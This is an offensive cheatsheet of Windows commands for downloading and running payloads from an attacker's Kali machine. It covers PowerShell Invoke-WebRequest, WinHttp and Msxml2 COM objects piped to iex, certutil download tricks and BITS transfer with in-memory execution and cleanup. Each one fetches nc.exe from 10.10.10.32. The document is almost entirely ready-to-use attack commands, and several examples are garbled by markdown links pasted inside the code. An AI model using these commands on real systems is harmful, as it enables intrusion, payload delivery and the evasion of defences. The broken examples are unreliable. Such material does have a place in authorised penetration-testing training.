## Windows HTTP Download & In-Memory Execution — Commands Cheatsheet (Windows Only)

### Quick Placeholder Guide

* `<KALI_IP>`: IP address of your Kali attack machine (e.g., `10.10.10.32`).
* `<REMOTE_FILE>`: Name of the binary or script hosted on your Kali server (e.g., `nc.exe` or `payload.ps1`).
* `<DEST_PATH>`: Full destination path on the Windows target (e.g., `C:\Users\Public\nc.exe`).

---

### 1. `Invoke-WebRequest` & `Invoke-RestMethod` (Download to Disk) — Windows Only

* **Use Case:** Standard PowerShell cmdlets for downloading files over HTTP/S to disk. Leaves a distinct `WindowsPowerShell/5.1` User-Agent signature in web logs.

#### A. Using `Invoke-WebRequest`

**Template:**

```powershell
Invoke-WebRequest http://<KALI_IP>/<REMOTE_FILE> -OutFile "<DEST_PATH>"
```

**Example:**

```powershell
Invoke-WebRequest [http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe) -OutFile "C:\Users\Public\nc.exe"
```

#### B. Using `Invoke-RestMethod`

**Template:**

```powershell
Invoke-RestMethod http://<KALI_IP>/<REMOTE_FILE> -OutFile "<DEST_PATH>"
```

**Example:**

```powershell
Invoke-RestMethod [http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe) -OutFile "C:\Users\Public\nc.exe"
```

---

### 2. COM Object Download & In-Memory Execution (`WinHttp` & `Msxml2`) — Windows Only

* **Use Case:** Fetch and execute PowerShell scripts directly in memory (`iex`) via COM objects when `Invoke-WebRequest` is restricted or blocked.

#### A. `WinHttp.WinHttpRequest.5.1` (`User-Agent: WinHttp.WinHttpRequest.5`)

**Template:**

```powershell
$h=new-object -com WinHttp.WinHttpRequest.5.1; $h.open('GET','http://<KALI_IP>/<REMOTE_FILE>',$false); $h.send(); iex$h.ResponseText
```

**Example:**

```powershell
$h=new-object -com WinHttp.WinHttpRequest.5.1; $h.open('GET','[http://10.10.10.32/nc.exe',$false](http://10.10.10.32/nc.exe',$false)); $h.send(); iex$h.ResponseText
```

#### B. `Msxml2.XMLHTTP` (`User-Agent: MSIE 7.0`)

**Template:**

```powershell
$h=New-Object -ComObject Msxml2.XMLHTTP; $h.open('GET','http://<KALI_IP>/<REMOTE_FILE>',$false); $h.send(); iex$h.responseText
```

**Example:**

```powershell
$h=New-Object -ComObject Msxml2.XMLHTTP; $h.open('GET','[http://10.10.10.32/nc.exe',$false](http://10.10.10.32/nc.exe',$false)); $h.send(); iex$h.responseText
```

---

### 3. `certutil.exe` Download (`User-Agent: Microsoft-CryptoAPI/10.0`) — Windows Only

* **Use Case:** Native Windows CLI binary to download files over HTTP without opening PowerShell.

#### A. Using `-urlcache`

**Template:**

```cmd
certutil -urlcache -split -f http://<KALI_IP>/<REMOTE_FILE>
```

**Example:**

```cmd
certutil -urlcache -split -f [http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe)
```

#### B. Using `-verifyctl`

**Template:**

```cmd
certutil -verifyctl -split -f http://<KALI_IP>/<REMOTE_FILE>
```

**Example:**

```cmd
certutil -verifyctl -split -f [http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe)
```

---

### 4. BITS Download & Execution (`User-Agent: Microsoft BITS/7.8`) — Windows Only

* **Use Case:** Download a script via Background Intelligent Transfer Service (`Start-BitsTransfer`) into `%TEMP%`, execute it in memory (`iex`), and immediately remove the temporary file.

**Template:**

```powershell
Import-Module bitstransfer; Start-BitsTransfer 'http://<KALI_IP>/<REMOTE_FILE>' $env:temp\t; $r=gc$env:temp\t; rm $env:temp\t; iex$r
```

**Example:**

```powershell
Import-Module bitstransfer; Start-BitsTransfer '[http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe)' $env:temp\t; $r=gc$env:temp\t; rm $env:temp\t; iex$r
```
